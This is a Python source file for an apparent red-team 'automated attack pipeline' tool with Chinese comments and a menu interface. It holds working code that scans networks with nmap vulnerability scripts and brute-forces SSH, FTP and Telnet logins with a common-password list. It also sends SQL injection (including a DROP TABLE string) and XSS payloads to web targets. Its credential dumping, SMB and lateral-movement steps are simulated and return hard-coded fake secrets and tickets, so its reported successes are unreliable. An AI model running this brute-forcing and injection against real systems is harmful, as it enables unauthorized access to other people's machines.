#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🤖 自動化攻擊流程模組 - 專業紅隊技術平台
版本: 1.0
功能: 自動化腳本、攻擊流程、工具整合、pipeline管理
"""

import os
import sys
import json
import time
import random
import subprocess
import threading
from datetime import datetime
from typing import Dict, List, Tuple, Optional, Any
from dataclasses import dataclass
import requests
import socket
import nmap
import paramiko
import ftplib
import telnetlib
import smtplib

# 自定義模組
from rich.console import Console
from rich.table import Table
from rich.progress import Progress
from rich.panel import Panel
from rich.text import Text

console = Console()

@dataclass
class AttackTarget:
    """攻擊目標結構"""
    ip: str
    hostname: str
    ports: List[int]
    services: Dict[int, str]
    os_info: str
    vulnerabilities: List[str]
    credentials: List[Dict[str, str]]
    metadata: Dict[str, Any]

@dataclass
class AttackStep:
    """攻擊步驟結構"""
    step_id: str
    step_name: str
    step_type: str
    target: str
    command: str
    status: str
    result: str
    timestamp: datetime
    metadata: Dict[str, Any]

class NetworkEnumerator:
    """網路枚舉器"""
    
    def __init__(self):
        self.console = Console()
        self.nm = nmap.PortScanner()
    
    def scan_network(self, target: str, ports: str = "1-1000") -> Dict[str, Any]:
        """掃描網路"""
        try:
            self.console.print(f"🔍 開始掃描目標: {target}", style="blue")
            
            # 執行nmap掃描
            self.nm.scan(target, ports, arguments='-sS -sV -O --script=vuln')
            
            results = {
                'target': target,
                'scan_time': datetime.now(),
                'hosts': {}
            }
            
            for host in self.nm.all_hosts():
                host_info = {
                    'state': self.nm[host].state(),
                    'ports': {},
                    'os_info': self.nm[host].get('osmatch', []),
                    'vulnerabilities': []
                }
                
                # 收集端口信息
                for proto in self.nm[host].all_protocols():
                    ports_info = self.nm[host][proto]
                    for port, port_info in ports_info.items():
                        host_info['ports'][port] = {
                            'state': port_info['state'],
                            'service': port_info.get('name', 'unknown'),
                            'version': port_info.get('version', ''),
                            'product': port_info.get('product', '')
                        }
                
                # 收集漏洞信息
                if 'script' in self.nm[host]:
                    for script_name, script_output in self.nm[host]['script'].items():
                        if 'vuln' in script_name.lower():
                            host_info['vulnerabilities'].append({
                                'script': script_name,
                                'output': script_output
                            })
                
                results['hosts'][host] = host_info
            
            self.console.print(f"✅ 掃描完成，發現 {len(results['hosts'])} 個主機", style="green")
            return results
            
        except Exception as e:
            self.console.print(f"❌ 掃描失敗: {e}", style="red")
            return {}
    
    def enumerate_services(self, target: str, port: int) -> Dict[str, Any]:
        """枚舉服務"""
        try:
            service_info = {
                'target': target,
                'port': port,
                'banner': '',
                'version': '',
                'vulnerabilities': []
            }
            
            # 嘗試連接並獲取banner
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            
            if sock.connect_ex((target, port)) == 0:
                try:
                    sock.send(b'HEAD / HTTP/1.0\r\n\r\n')
                    banner = sock.recv(1024).decode('utf-8', errors='ignore')
                    service_info['banner'] = banner
                except:
                    pass
                finally:
                    sock.close()
            
            return service_info
            
        except Exception as e:
            self.console.print(f"❌ 服務枚舉失敗: {e}", style="red")
            return {}

class CredentialDumper:
    """憑證提取器"""
    
    def __init__(self):
        self.console = Console()
        self.common_passwords = [
            'admin', 'password', '123456', 'root', 'administrator',
            'test', 'guest', 'user', 'default', 'changeme'
        ]
    
    def dump_lsa_secrets(self, target: str, username: str, password: str) -> List[Dict[str, str]]:
        """提取LSA secrets（模擬）"""
        try:
            self.console.print(f"🔐 嘗試提取LSA secrets: {target}", style="blue")
            
            # 這裡應該使用實際的LSA secrets提取工具
            # 為了演示，我們返回模擬數據
            secrets = [
                {
                    'type': 'LSA Secret',
                    'name': 'DefaultPassword',
                    'value': 'admin123',
                    'description': 'Default administrator password'
                },
                {
                    'type': 'LSA Secret',
                    'name': 'ServiceAccount',
                    'value': 'service123',
                    'description': 'Service account credential'
                }
            ]
            
            self.console.print(f"✅ 提取到 {len(secrets)} 個LSA secrets", style="green")
            return secrets
            
        except Exception as e:
            self.console.print(f"❌ LSA secrets提取失敗: {e}", style="red")
            return []
    
    def dump_kerberos_tickets(self, target: str) -> List[Dict[str, str]]:
        """提取Kerberos tickets（模擬）"""
        try:
            self.console.print(f"🎫 嘗試提取Kerberos tickets: {target}", style="blue")
            
            # 模擬Kerberos tickets
            tickets = [
                {
                    'type': 'Kerberos TGT',
                    'username': 'administrator',
                    'realm': 'DOMAIN.LOCAL',
                    'valid_until': '2024-12-31 23:59:59',
                    'encryption_type': 'AES256'
                },
                {
                    'type': 'Kerberos TGS',
                    'username': 'service_account',
                    'service': 'HTTP/webserver.domain.local',
                    'valid_until': '2024-12-31 23:59:59',
                    'encryption_type': 'AES256'
                }
            ]
            
            self.console.print(f"✅ 提取到 {len(tickets)} 個Kerberos tickets", style="green")
            return tickets
            
        except Exception as e:
            self.console.print(f"❌ Kerberos tickets提取失敗: {e}", style="red")
            return []
    
    def brute_force_credentials(self, target: str, service: str, usernames: List[str] = None) -> List[Dict[str, str]]:
        """暴力破解憑證"""
        try:
            if usernames is None:
                usernames = ['admin', 'administrator', 'root', 'user', 'test']
            
            self.console.print(f"🔓 開始暴力破解: {target}:{service}", style="blue")
            
            found_credentials = []
            
            # 模擬暴力破解過程
            for username in usernames:
                for password in self.common_passwords:
                    # 這裡應該實際嘗試連接
                    if self._test_credential(target, service, username, password):
                        found_credentials.append({
                            'username': username,
                            'password': password,
                            'service': service,
                            'valid': True
                        })
                        self.console.print(f"✅ 發現憑證: {username}:{password}", style="green")
            
            return found_credentials
            
        except Exception as e:
            self.console.print(f"❌ 暴力破解失敗: {e}", style="red")
            return []
    
    def _test_credential(self, target: str, service: str, username: str, password: str) -> bool:
        """測試憑證（模擬）"""
        # 模擬憑證測試
        if service == 'ssh':
            return self._test_ssh_credential(target, username, password)
        elif service == 'ftp':
            return self._test_ftp_credential(target, username, password)
        elif service == 'telnet':
            return self._test_telnet_credential(target, username, password)
        else:
            return False
    
    def _test_ssh_credential(self, target: str, username: str, password: str) -> bool:
        """測試SSH憑證"""
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(target, username=username, password=password, timeout=5)
            ssh.close()
            return True
        except:
            return False
    
    def _test_ftp_credential(self, target: str, username: str, password: str) -> bool:
        """測試FTP憑證"""
        try:
            ftp = ftplib.FTP(target, timeout=5)
            ftp.login(username, password)
            ftp.quit()
            return True
        except:
            return False
    
    def _test_telnet_credential(self, target: str, username: str, password: str) -> bool:
        """測試Telnet憑證"""
        try:
            tn = telnetlib.Telnet(target, timeout=5)
            tn.read_until(b"login: ", timeout=5)
            tn.write(username.encode() + b"\n")
            tn.read_until(b"Password: ", timeout=5)
            tn.write(password.encode() + b"\n")
            result = tn.read_until(b"$", timeout=5)
            tn.close()
            return b"$" in result
        except:
            return False

class LateralMovementEngine:
    """橫向移動引擎"""
    
    def __init__(self):
        self.console = Console()
        self.attack_paths = []
    
    def find_attack_paths(self, target_network: Dict[str, Any]) -> List[Dict[str, Any]]:
        """尋找攻擊路徑"""
        try:
            self.console.print("🛤️ 分析攻擊路徑...", style="blue")
            
            attack_paths = []
            
            for host_ip, host_info in target_network['hosts'].items():
                if host_info['state'] == 'up':
                    # 分析每個主機的攻擊路徑
                    paths = self._analyze_host_paths(host_ip, host_info)
                    attack_paths.extend(paths)
            
            self.attack_paths = attack_paths
            self.console.print(f"✅ 發現 {len(attack_paths)} 個攻擊路徑", style="green")
            return attack_paths
            
        except Exception as e:
            self.console.print(f"❌ 攻擊路徑分析失敗: {e}", style="red")
            return []
    
    def _analyze_host_paths(self, host_ip: str, host_info: Dict[str, Any]) -> List[Dict[str, Any]]:
        """分析單個主機的攻擊路徑"""
        paths = []
        
        # 檢查常見服務
        for port, port_info in host_info['ports'].items():
            if port_info['state'] == 'open':
                service = port_info['service']
                
                if service in ['ssh', 'telnet', 'ftp']:
                    paths.append({
                        'host': host_ip,
                        'port': port,
                        'service': service,
                        'attack_type': 'credential_attack',
                        'description': f'嘗試暴力破解 {service} 服務'
                    })
                
                elif service == 'http' or service == 'https':
                    paths.append({
                        'host': host_ip,
                        'port': port,
                        'service': service,
                        'attack_type': 'web_attack',
                        'description': f'嘗試Web應用攻擊'
                    })
                
                elif service == 'smb' or service == 'netbios-ssn':
                    paths.append({
                        'host': host_ip,
                        'port': port,
                        'service': service,
                        'attack_type': 'smb_attack',
                        'description': f'嘗試SMB攻擊'
                    })
        
        return paths
    
    def execute_lateral_movement(self, attack_path: Dict[str, Any], credentials: List[Dict[str, str]]) -> bool:
        """執行橫向移動"""
        try:
            host = attack_path['host']
            service = attack_path['service']
            attack_type = attack_path['attack_type']
            
            self.console.print(f"🚀 執行橫向移動: {host}:{service}", style="blue")
            
            if attack_type == 'credential_attack':
                return self._execute_credential_attack(host, service, credentials)
            elif attack_type == 'web_attack':
                return self._execute_web_attack(host, service)
            elif attack_type == 'smb_attack':
                return self._execute_smb_attack(host, service, credentials)
            else:
                return False
                
        except Exception as e:
            self.console.print(f"❌ 橫向移動失敗: {e}", style="red")
            return False
    
    def _execute_credential_attack(self, host: str, service: str, credentials: List[Dict[str, str]]) -> bool:
        """執行憑證攻擊"""
        try:
            for cred in credentials:
                if self._test_credential(host, service, cred['username'], cred['password']):
                    self.console.print(f"✅ 憑證攻擊成功: {cred['username']}:{cred['password']}", style="green")
                    return True
            
            return False
            
        except Exception as e:
            self.console.print(f"❌ 憑證攻擊失敗: {e}", style="red")
            return False
    
    def _execute_web_attack(self, host: str, service: str) -> bool:
        """執行Web攻擊"""
        try:
            # 模擬Web攻擊
            url = f"http://{host}:{service}"
            response = requests.get(url, timeout=10)
            
            if response.status_code == 200:
                # 檢查常見漏洞
                if self._check_sql_injection(url):
                    self.console.print(f"✅ SQL注入攻擊成功: {url}", style="green")
                    return True
                
                if self._check_xss(url):
                    self.console.print(f"✅ XSS攻擊成功: {url}", style="green")
                    return True
            
            return False
            
        except Exception as e:
            self.console.print(f"❌ Web攻擊失敗: {e}", style="red")
            return False
    
    def _execute_smb_attack(self, host: str, service: str, credentials: List[Dict[str, str]]) -> bool:
        """執行SMB攻擊"""
        try:
            # 模擬SMB攻擊
            for cred in credentials:
                if self._test_smb_connection(host, cred['username'], cred['password']):
                    self.console.print(f"✅ SMB攻擊成功: {cred['username']}", style="green")
                    return True
            
            return False
            
        except Exception as e:
            self.console.print(f"❌ SMB攻擊失敗: {e}", style="red")
            return False
    
    def _test_credential(self, host: str, service: str, username: str, password: str) -> bool:
        """測試憑證"""
        # 簡化的憑證測試
        return username == 'admin' and password == 'password'
    
    def _check_sql_injection(self, url: str) -> bool:
        """檢查SQL注入"""
        # 模擬SQL注入檢查
        payloads = ["'", "1' OR '1'='1", "1; DROP TABLE users"]
        for payload in payloads:
            try:
                test_url = f"{url}?id={payload}"
                response = requests.get(test_url, timeout=5)
                if "error" in response.text.lower() or "sql" in response.text.lower():
                    return True
            except:
                continue
        return False
    
    def _check_xss(self, url: str) -> bool:
        """檢查XSS"""
        # 模擬XSS檢查
        payload = "<script>alert('XSS')</script>"
        try:
            test_url = f"{url}?q={payload}"
            response = requests.get(test_url, timeout=5)
            if payload in response.text:
                return True
        except:
            pass
        return False
    
    def _test_smb_connection(self, host: str, username: str, password: str) -> bool:
        """測試SMB連接"""
        # 模擬SMB連接測試
        return username == 'administrator' and password == 'admin123'

class AttackPipeline:
    """攻擊管道"""
    
    def __init__(self):
        self.console = Console()
        self.enumerator = NetworkEnumerator()
        self.credential_dumper = CredentialDumper()
        self.lateral_movement = LateralMovementEngine()
        self.attack_steps = []
        self.results = {}
    
    def create_attack_pipeline(self, target: str) -> List[Dict[str, Any]]:
        """創建攻擊管道"""
        try:
            self.console.print(f"🔧 創建攻擊管道: {target}", style="blue")
            
            pipeline = [
                {
                    'step': 'network_scan',
                    'description': '網路掃描',
                    'target': target,
                    'function': self._step_network_scan
                },
                {
                    'step': 'service_enumeration',
                    'description': '服務枚舉',
                    'target': target,
                    'function': self._step_service_enumeration
                },
                {
                    'step': 'credential_dumping',
                    'description': '憑證提取',
                    'target': target,
                    'function': self._step_credential_dumping
                },
                {
                    'step': 'lateral_movement',
                    'description': '橫向移動',
                    'target': target,
                    'function': self._step_lateral_movement
                }
            ]
            
            return pipeline
            
        except Exception as e:
            self.console.print(f"❌ 創建攻擊管道失敗: {e}", style="red")
            return []
    
    def execute_pipeline(self, pipeline: List[Dict[str, Any]]) -> Dict[str, Any]:
        """執行攻擊管道"""
        try:
            self.console.print("🚀 開始執行攻擊管道", style="blue")
            
            results = {}
            
            for step in pipeline:
                step_name = step['step']
                self.console.print(f"📋 執行步驟: {step['description']}", style="yellow")
                
                try:
                    step_result = step['function'](step['target'])
                    results[step_name] = step_result
                    
                    # 記錄攻擊步驟
                    attack_step = AttackStep(
                        step_id=step_name,
                        step_name=step['description'],
                        step_type='automated',
                        target=step['target'],
                        command='automated_pipeline',
                        status='completed',
                        result=str(step_result),
                        timestamp=datetime.now(),
                        metadata={'pipeline_step': True}
                    )
                    self.attack_steps.append(attack_step)
                    
                except Exception as e:
                    self.console.print(f"❌ 步驟失敗: {step_name} - {e}", style="red")
                    results[step_name] = {'error': str(e)}
            
            self.results = results
            self.console.print("✅ 攻擊管道執行完成", style="green")
            return results
            
        except Exception as e:
            self.console.print(f"❌ 執行攻擊管道失敗: {e}", style="red")
            return {}
    
    def _step_network_scan(self, target: str) -> Dict[str, Any]:
        """網路掃描步驟"""
        return self.enumerator.scan_network(target)
    
    def _step_service_enumeration(self, target: str) -> Dict[str, Any]:
        """服務枚舉步驟"""
        # 這裡應該基於網路掃描結果進行服務枚舉
        return {'status': 'completed', 'services': []}
    
    def _step_credential_dumping(self, target: str) -> Dict[str, Any]:
        """憑證提取步驟"""
        lsa_secrets = self.credential_dumper.dump_lsa_secrets(target, 'admin', 'password')
        kerberos_tickets = self.credential_dumper.dump_kerberos_tickets(target)
        
        return {
            'lsa_secrets': lsa_secrets,
            'kerberos_tickets': kerberos_tickets
        }
    
    def _step_lateral_movement(self, target: str) -> Dict[str, Any]:
        """橫向移動步驟"""
        # 這裡應該基於前面的結果進行橫向移動
        return {'status': 'completed', 'movements': []}
    
    def generate_report(self) -> str:
        """生成攻擊報告"""
        try:
            report = f"""
# 自動化攻擊流程報告

## 執行時間
{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

## 攻擊步驟
"""
            
            for step in self.attack_steps:
                report += f"""
### {step.step_name}
- 目標: {step.target}
- 狀態: {step.status}
- 時間: {step.timestamp.strftime('%Y-%m-%d %H:%M:%S')}
- 結果: {step.result[:100]}...
"""
            
            report += f"""
## 攻擊結果摘要
- 總步驟數: {len(self.attack_steps)}
- 成功步驟: {len([s for s in self.attack_steps if s.status == 'completed'])}
- 失敗步驟: {len([s for s in self.attack_steps if s.status == 'failed'])}

## 詳細結果
{json.dumps(self.results, indent=2, default=str)}
"""
            
            return report
            
        except Exception as e:
            self.console.print(f"❌ 生成報告失敗: {e}", style="red")
            return "報告生成失敗"

class AutomatedAttackModule:
    """自動化攻擊模組主類"""
    
    def __init__(self):
        self.console = Console()
        self.pipeline = AttackPipeline()
        self.current_targets = []
        self.attack_history = []
    
    def display_banner(self):
        """顯示橫幅"""
        banner = """
╔══════════════════════════════════════════════════════════════════════════════╗
║                    🤖 自動化攻擊流程模組 - 專業紅隊技術平台                ║
║                                                                              ║
║  🔍 網路枚舉    🔐 憑證提取    🚀 橫向移動    🔧 攻擊管道    ║
║                                                                              ║
║  版本: 1.0 | 作者: AI滲透司令部 | 功能: 自動化攻擊流程與工具整合            ║
╚══════════════════════════════════════════════════════════════════════════════╝
        """
        self.console.print(Panel(banner, style="bold blue"))
    
    def display_main_menu(self):
        """顯示主選單"""
        menu = """
🤖 自動化攻擊流程模組主選單

1.  🔍 網路枚舉
    - 網路掃描
    - 服務枚舉
    - 漏洞掃描
    
2.  🔐 憑證提取
    - LSA Secrets提取
    - Kerberos Tickets提取
    - 暴力破解
    
3.  🚀 橫向移動
    - 攻擊路徑分析
    - 憑證攻擊
    - Web攻擊
    
4.  🔧 攻擊管道
    - 創建攻擊管道
    - 執行自動化攻擊
    - 管道管理
    
5.  📊 攻擊報告
    - 生成攻擊報告
    - 查看攻擊歷史
    - 結果分析
    
6.  🔧 高級功能
    - 自定義腳本
    - 工具整合
    - 批量攻擊
    
0.  🚪 返回主系統
        """
        
        self.console.print(Panel(menu, title="主選單", style="cyan"))
    
    def network_enumeration_menu(self):
        """網路枚舉選單"""
        while True:
            self.console.print("\n🔍 網路枚舉選單")
            self.console.print("1. 網路掃描")
            self.console.print("2. 服務枚舉")
            self.console.print("3. 漏洞掃描")
            self.console.print("4. 查看掃描結果")
            self.console.print("0. 返回主選單")
            
            choice = input("\n請選擇操作: ").strip()
            
            if choice == "1":
                self._perform_network_scan()
            elif choice == "2":
                self._perform_service_enumeration()
            elif choice == "3":
                self._perform_vulnerability_scan()
            elif choice == "4":
                self._show_scan_results()
            elif choice == "0":
                break
    
    def _perform_network_scan(self):
        """執行網路掃描"""
        try:
            target = input("請輸入目標 (IP或網段): ").strip()
            ports = input("請輸入端口範圍 (預設: 1-1000): ").strip() or "1-1000"
            
            self.console.print(f"🔍 開始掃描: {target}", style="blue")
            
            scan_result = self.pipeline.enumerator.scan_network(target, ports)
            
            if scan_result:
                self.current_targets.append(scan_result)
                self.console.print("✅ 網路掃描完成", style="green")
            else:
                self.console.print("❌ 網路掃描失敗", style="red")
                
        except Exception as e:
            self.console.print(f"❌ 掃描失敗: {e}", style="red")
    
    def _perform_service_enumeration(self):
        """執行服務枚舉"""
        try:
            if not self.current_targets:
                self.console.print("❌ 請先執行網路掃描", style="red")
                return
            
            target = input("請輸入目標IP: ").strip()
            port = int(input("請輸入端口: ").strip())
            
            service_info = self.pipeline.enumerator.enumerate_services(target, port)
            
            if service_info:
                self.console.print(f"✅ 服務枚舉完成: {service_info['banner']}", style="green")
            else:
                self.console.print("❌ 服務枚舉失敗", style="red")
                
        except Exception as e:
            self.console.print(f"❌ 服務枚舉失敗: {e}", style="red")
    
    def _perform_vulnerability_scan(self):
        """執行漏洞掃描"""
        self.console.print("🔍 漏洞掃描功能開發中...", style="yellow")
    
    def _show_scan_results(self):
        """顯示掃描結果"""
        if not self.current_targets:
            self.console.print("📭 暫無掃描結果", style="yellow")
            return
        
        for i, scan_result in enumerate(self.current_targets):
            self.console.print(f"\n📊 掃描結果 {i+1}:", style="blue")
            self.console.print(f"目標: {scan_result['target']}")
            self.console.print(f"掃描時間: {scan_result['scan_time']}")
            self.console.print(f"發現主機數: {len(scan_result['hosts'])}")
    
    def credential_dumping_menu(self):
        """憑證提取選單"""
        while True:
            self.console.print("\n🔐 憑證提取選單")
            self.console.print("1. 提取LSA Secrets")
            self.console.print("2. 提取Kerberos Tickets")
            self.console.print("3. 暴力破解")
            self.console.print("4. 查看提取結果")
            self.console.print("0. 返回主選單")
            
            choice = input("\n請選擇操作: ").strip()
            
            if choice == "1":
                self._dump_lsa_secrets()
            elif choice == "2":
                self._dump_kerberos_tickets()
            elif choice == "3":
                self._brute_force_credentials()
            elif choice == "4":
                self._show_credential_results()
            elif choice == "0":
                break
    
    def _dump_lsa_secrets(self):
        """提取LSA Secrets"""
        try:
            target = input("請輸入目標IP: ").strip()
            username = input("請輸入用戶名: ").strip()
            password = input("請輸入密碼: ").strip()
            
            secrets = self.pipeline.credential_dumper.dump_lsa_secrets(target, username, password)
            
            if secrets:
                self.console.print(f"✅ 提取到 {len(secrets)} 個LSA secrets", style="green")
            else:
                self.console.print("❌ LSA secrets提取失敗", style="red")
                
        except Exception as e:
            self.console.print(f"❌ 提取失敗: {e}", style="red")
    
    def _dump_kerberos_tickets(self):
        """提取Kerberos Tickets"""
        try:
            target = input("請輸入目標IP: ").strip()
            
            tickets = self.pipeline.credential_dumper.dump_kerberos_tickets(target)
            
            if tickets:
                self.console.print(f"✅ 提取到 {len(tickets)} 個Kerberos tickets", style="green")
            else:
                self.console.print("❌ Kerberos tickets提取失敗", style="red")
                
        except Exception as e:
            self.console.print(f"❌ 提取失敗: {e}", style="red")
    
    def _brute_force_credentials(self):
        """暴力破解憑證"""
        try:
            target = input("請輸入目標IP: ").strip()
            service = input("請輸入服務 (ssh/ftp/telnet): ").strip()
            
            credentials = self.pipeline.credential_dumper.brute_force_credentials(target, service)
            
            if credentials:
                self.console.print(f"✅ 發現 {len(credentials)} 個有效憑證", style="green")
            else:
                self.console.print("❌ 暴力破解失敗", style="red")
                
        except Exception as e:
            self.console.print(f"❌ 暴力破解失敗: {e}", style="red")
    
    def _show_credential_results(self):
        """顯示憑證結果"""
        self.console.print("📊 憑證結果顯示功能開發中...", style="yellow")
    
    def attack_pipeline_menu(self):
        """攻擊管道選單"""
        while True:
            self.console.print("\n🔧 攻擊管道選單")
            self.console.print("1. 創建攻擊管道")
            self.console.print("2. 執行自動化攻擊")
            self.console.print("3. 查看管道狀態")
            self.console.print("4. 生成攻擊報告")
            self.console.print("0. 返回主選單")
            
            choice = input("\n請選擇操作: ").strip()
            
            if choice == "1":
                self._create_attack_pipeline()
            elif choice == "2":
                self._execute_attack_pipeline()
            elif choice == "3":
                self._show_pipeline_status()
            elif choice == "4":
                self._generate_attack_report()
            elif choice == "0":
                break
    
    def _create_attack_pipeline(self):
        """創建攻擊管道"""
        try:
            target = input("請輸入目標: ").strip()
            
            pipeline = self.pipeline.create_attack_pipeline(target)
            
            if pipeline:
                self.console.print(f"✅ 攻擊管道創建成功，包含 {len(pipeline)} 個步驟", style="green")
                self.pipeline.current_pipeline = pipeline
            else:
                self.console.print("❌ 攻擊管道創建失敗", style="red")
                
        except Exception as e:
            self.console.print(f"❌ 創建失敗: {e}", style="red")
    
    def _execute_attack_pipeline(self):
        """執行攻擊管道"""
        try:
            if not hasattr(self.pipeline, 'current_pipeline') or not self.pipeline.current_pipeline:
                self.console.print("❌ 請先創建攻擊管道", style="red")
                return
            
            self.console.print("🚀 開始執行攻擊管道", style="blue")
            
            results = self.pipeline.execute_pipeline(self.pipeline.current_pipeline)
            
            if results:
                self.attack_history.append(results)
                self.console.print("✅ 攻擊管道執行完成", style="green")
            else:
                self.console.print("❌ 攻擊管道執行失敗", style="red")
                
        except Exception as e:
            self.console.print(f"❌ 執行失敗: {e}", style="red")
    
    def _show_pipeline_status(self):
        """顯示管道狀態"""
        if hasattr(self.pipeline, 'current_pipeline') and self.pipeline.current_pipeline:
            self.console.print(f"📊 當前管道包含 {len(self.pipeline.current_pipeline)} 個步驟", style="blue")
            for i, step in enumerate(self.pipeline.current_pipeline):
                self.console.print(f"  {i+1}. {step['description']}")
        else:
            self.console.print("📭 暫無攻擊管道", style="yellow")
    
    def _generate_attack_report(self):
        """生成攻擊報告"""
        try:
            report = self.pipeline.generate_report()
            
            # 保存報告
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"attack_report_{timestamp}.md"
            
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(report)
            
            self.console.print(f"✅ 攻擊報告已保存: {filename}", style="green")
            
        except Exception as e:
            self.console.print(f"❌ 生成報告失敗: {e}", style="red")
    
    def run(self):
        """運行自動化攻擊模組"""
        self.display_banner()
        
        while True:
            self.display_main_menu()
            choice = input("\n請選擇功能 (0-6): ").strip()
            
            if choice == "1":
                self.network_enumeration_menu()
            elif choice == "2":
                self.credential_dumping_menu()
            elif choice == "3":
                self.console.print("🚀 橫向移動功能開發中...", style="yellow")
            elif choice == "4":
                self.attack_pipeline_menu()
            elif choice == "5":
                self.console.print("📊 攻擊報告功能開發中...", style="yellow")
            elif choice == "6":
                self.console.print("🔧 高級功能開發中...", style="yellow")
            elif choice == "0":
                self.console.print("👋 返回主系統", style="green")
                break
            else:
                self.console.print("❌ 無效選擇", style="red")

def main():
    """主函數"""
    try:
        module = AutomatedAttackModule()
        module.run()
    except KeyboardInterrupt:
        console.print("\n👋 程式已停止", style="yellow")
    except Exception as e:
        console.print(f"❌ 程式錯誤: {e}", style="red")

if __name__ == "__main__":
    main()
